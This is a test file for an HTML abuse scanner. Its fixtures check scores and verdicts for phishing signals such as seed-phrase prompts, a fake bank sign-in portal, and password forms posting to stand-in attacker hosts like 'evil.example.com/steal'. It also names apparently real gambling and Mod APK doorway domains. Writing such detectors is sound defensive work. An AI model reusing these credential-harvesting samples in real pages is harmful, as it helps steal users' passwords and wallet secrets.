import assert from "node:assert/strict";
import { test } from "vitest";

import { scanHtml } from "../src/worker/scan.ts";

// Clean HTML — no risk signals at all.
test("scanHtml: clean simple HTML doc has status=clean, lifecycle=active, score=0", () => {
  const html = "<!doctype html><html><head><title>Hello</title></head><body><p>Hello world</p></body></html>";
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
  assert.deepEqual(result.reasons, []);
});

// wallet_keywords — "metamask" → weight 25.
test("scanHtml: wallet keyword 'metamask' produces wallet_keywords reason, weight 25", () => {
  const html = "<!doctype html><html><body><p>Connect with MetaMask to continue.</p></body></html>";
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "wallet_keywords");
  assert.ok(reason, "expected wallet_keywords reason");
  assert.equal(reason!.weight, 25);
  assert.equal(result.score, 25);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// wallet_keywords — "seed phrase" → weight 25.
test("scanHtml: 'seed phrase' keyword produces wallet_keywords reason", () => {
  const html = "<!doctype html><html><body><p>Enter your seed phrase here.</p></body></html>";
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "wallet_keywords");
  assert.ok(reason, "expected wallet_keywords reason");
  assert.equal(reason!.weight, 25);
});

// short_link_reference — bit.ly URL host → weight 10.
test("scanHtml: bit.ly host produces short_link_reference reason, weight 10", () => {
  const html = "<!doctype html><html><body><a href='https://bit.ly/abc'>click</a></body></html>";
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "short_link_reference");
  assert.ok(reason, "expected short_link_reference reason");
  assert.equal(reason!.weight, 10);
  assert.equal(result.score, 10);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// Substrings like content.com / document.cookie must NOT trigger t.co short_link_reference.
test("scanHtml: ignores substring 't.co' inside normal domains and SVG http namespaces", () => {
  const html = [
    "<!doctype html><html><body>",
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"></svg>',
    '<a href="https://content.example.com">docs</a>',
    "<script>const x = document.cookie; window.location.hash = '#tab';</script>",
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.reasons.find((r) => r.code === "short_link_reference"), undefined);
  assert.equal(result.reasons.find((r) => r.code === "mixed_content"), undefined);
  assert.equal(result.score, 10);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// Benign interactive page hitting top_navigation_attempt (10) + mixed_content (5) + short_link_reference (10) = 25 stays clean.
test("scanHtml: sandboxed JS nav + mixed_content + short_link stays clean (score 25)", () => {
  const html = [
    "<!doctype html><html><body>",
    "<script>window.location.href = '#section';</script>",
    "<a href='https://bit.ly/demo'>demo</a>",
    "<img src='http://example.com/img.png'>",
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.score, 25);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// Score >= 50 → suspicious / needs_review.
// wallet_keywords (25) + external_base_href (20) + short_link_reference (10) = 55 → suspicious/needs_review.
test("scanHtml: score 55 → status=suspicious, lifecycle=needs_review", () => {
  const html = [
    "<!doctype html><html><head><base href='https://evil.example.com/'></head><body>",
    "<p>Use MetaMask to connect.</p>",
    "<a href='https://bit.ly/abc'>link</a>",
    "</body></html>"
  ].join("");
  const result = scanHtml(html);

  // wallet_keywords=25, external_base_href=20, short_link_reference=10 → 55
  assert.equal(result.score, 55);
  assert.equal(result.status, "suspicious");
  assert.equal(result.lifecycle, "needs_review");
});

// Score >= 80 → blocked / blocked.
// external_password_form (40) + wallet_keywords (25) + external_base_href (20) = 85.
test("scanHtml: score >= 80 → status=blocked, lifecycle=blocked", () => {
  const html = [
    "<!doctype html><html><head><base href='https://evil.example.com/'></head><body>",
    '<form action="https://evil.example.com/steal"><input type="password"></form>',
    "<p>Enter your seed phrase to connect MetaMask.</p>",
    "</body></html>"
  ].join("");
  const result = scanHtml(html);

  assert.ok(result.score >= 80, `expected score >= 80, got ${result.score}`);
  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
});

// Score cap at 100.
test("scanHtml: score is capped at 100", () => {
  const html = [
    "<!doctype html><html><head>",
    '<base href="https://attacker.example.com">',
    "</head><body>",
    '<form action="https://evil.example.com/steal"><input type="password"></form>',
    "<p>Enter your seed phrase to claim your MetaMask wallet.</p>",
    "<script>window.location.href = 'https://evil.example.com';</script>",
    "<img src='http://plain-http.example.com/track.gif'>",
    "<a href='https://bit.ly/phish'>link</a>",
    '<iframe src="https://evil.example.com/login"></iframe>',
    "</body></html>"
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.score, 100);
});

// URLs are extracted from the HTML.
test("scanHtml: extracts https URLs from html", () => {
  const html = "<!doctype html><html><body><a href='https://example.com/path'>x</a></body></html>";
  const result = scanHtml(html);

  assert.ok(result.urls.includes("https://example.com/path"), `urls: ${JSON.stringify(result.urls)}`);
});

// mixed_content alone → weight 5, status=clean.
test("scanHtml: http:// reference produces mixed_content reason, weight 5", () => {
  const html = "<!doctype html><html><body><img src='http://example.com/img.png'></body></html>";
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "mixed_content");
  assert.ok(reason, "expected mixed_content reason");
  assert.equal(reason!.weight, 5);
  assert.equal(result.score, 5);
  assert.equal(result.status, "clean");
});

// external_password_form alone → weight 40, still clean (below 50).
test("scanHtml: external password form produces external_password_form reason, weight 40, status=clean", () => {
  const html = [
    "<!doctype html><html><body>",
    '<form action="https://external.example.com/submit">',
    '<input type="password" name="pw">',
    "</form></body></html>"
  ].join("");
  const result = scanHtml(html);

  const reason = result.reasons.find((r) => r.code === "external_password_form");
  assert.ok(reason, "expected external_password_form reason");
  assert.equal(reason!.weight, 40);
  assert.equal(result.score, 40);
  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
});

// Bank impersonation phishing without external form action (client-side fake banking portal) -> blocked.
test("scanHtml: fake commercial bank login portal without external action is blocked", () => {
  const html = [
    "<!doctype html><html><head><title>Commerce Bank – Online Banking</title></head><body>",
    "<h1>Sign in to Online Banking</h1>",
    "<p>Secure access to your accounts</p>",
    '<form><input type="email" name="email"><input type="password" name="password"><button>Sign In</button></form>',
    "<a href='#'>Forgot password?</a> <a href='#'>Enroll now</a>",
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "bank_credential_phishing"));
  assert.ok(result.reasons.some((r) => r.code === "credential_harvesting_portal"));
});

// External-action bank credential phishing -> blocked even if it tries to hide behind demo wording.
test("scanHtml: bank credential form posting to external URL is blocked even with demo wording", () => {
  const html = [
    "<!doctype html><html><body>",
    "<p>For demonstration only</p>",
    '<form action="https://attacker.example/collect"><p>Wells Fargo Online Banking</p><input type="password" name="pw"></form>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "external_password_form"));
  assert.ok(result.reasons.some((r) => r.code === "bank_credential_phishing"));
});

// Benign voice-pay UI prototype (3x5S8N39ZA-style) with explicit demo disclaimer -> clean.
test("scanHtml: benign voice-pay demo with explicit disclaimer stays clean", () => {
  const html = [
    "<!doctype html><html lang='zh-CN'><head><title>外单收银台语音支付 Demo</title></head><body>",
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"></svg>',
    "<p>仅供演示，不收集密码、短信或录音，不扣款。</p>",
    '<form><input type="text" name="phone" placeholder="手机号"><input type="text" name="otp" placeholder="验证码"></form>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
});

// Benign bank financial scorecard (no credential inputs) -> clean.
test("scanHtml: benign bank financial analysis scorecard stays clean", () => {
  const html = [
    "<!doctype html><html><head><title>Commerce Bank vs Chase Bank — Peer Scorecard</title></head><body>",
    "<h1>Regional Commercial Bank Comparison</h1><table><tr><td>ROE</td><td>14.2%</td></tr></table>",
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
});

// SE-Asian gambling/slot doorway (Khmer/Burmese Mahjong Ways 2 with outbound promo link) -> blocked.
test("scanHtml: SE-Asian Mahjong Ways 2 slot doorway with outbound promo link is blocked", () => {
  const html = [
    "<!doctype html><html><head><title>Mahjong Ways 2 · ផ្លូវម៉ាជុង ២</title></head><body>",
    "<p>ពិនិត្យឯកតាភ្នាល់ win cap និងកំណត់ត្រាមុនបង្វិលបង់ប្រាក់</p>",
    '<a href="https://iivg8.com">Mahjong Ways 2</a>',
    "</body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "blocked");
  assert.equal(result.lifecycle, "blocked");
  assert.ok(result.reasons.some((r) => r.code === "gambling_slot_doorway"));
  assert.ok(result.reasons.some((r) => r.code === "gambling_promo_outbound"));
});

// Self-contained play-money casino game (no outbound promo links) -> clean.
test("scanHtml: self-contained play-money casino game stays clean", () => {
  const html = [
    "<!doctype html><html><head><title>Nexus Play Money Casino</title>",
    '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">',
    "</head><body><p>Play-money demo. No deposits, no withdrawals, no real prizes.</p>",
    "<button>Spin Slot</button></body></html>",
  ].join("");
  const result = scanHtml(html);

  assert.equal(result.status, "clean");
  assert.equal(result.lifecycle, "active");
  assert.equal(result.score, 0);
});

// Turkish Mod APK doorway & source=bib bulk spam -> blocked.
test("scanHtml: Turkish Mod APK doorway and source=bib are flagged", () => {
  const apkHtml = [
    '<!doctype html><html lang="tr"><head><title>Toca Boca World Mod APK</title></head><body>',
    "<p>Modlu APK surumu; tum paketler acik, sinirsiz para ve reklamsiz deneyim.</p>",
    '<a href="https://tocabocaapk.app/">indir</a>',
    "</body></html>",
  ].join("");
  const contentOnly = scanHtml(apkHtml);
  assert.equal(contentOnly.status, "suspicious");
  assert.ok(contentOnly.reasons.some((r) => r.code === "apk_seo_doorway"));

  const withBib = scanHtml(apkHtml, { source: "bib" });
  assert.equal(withBib.status, "blocked");
  assert.ok(withBib.reasons.some((r) => r.code === "bulk_doorway_source"));
});
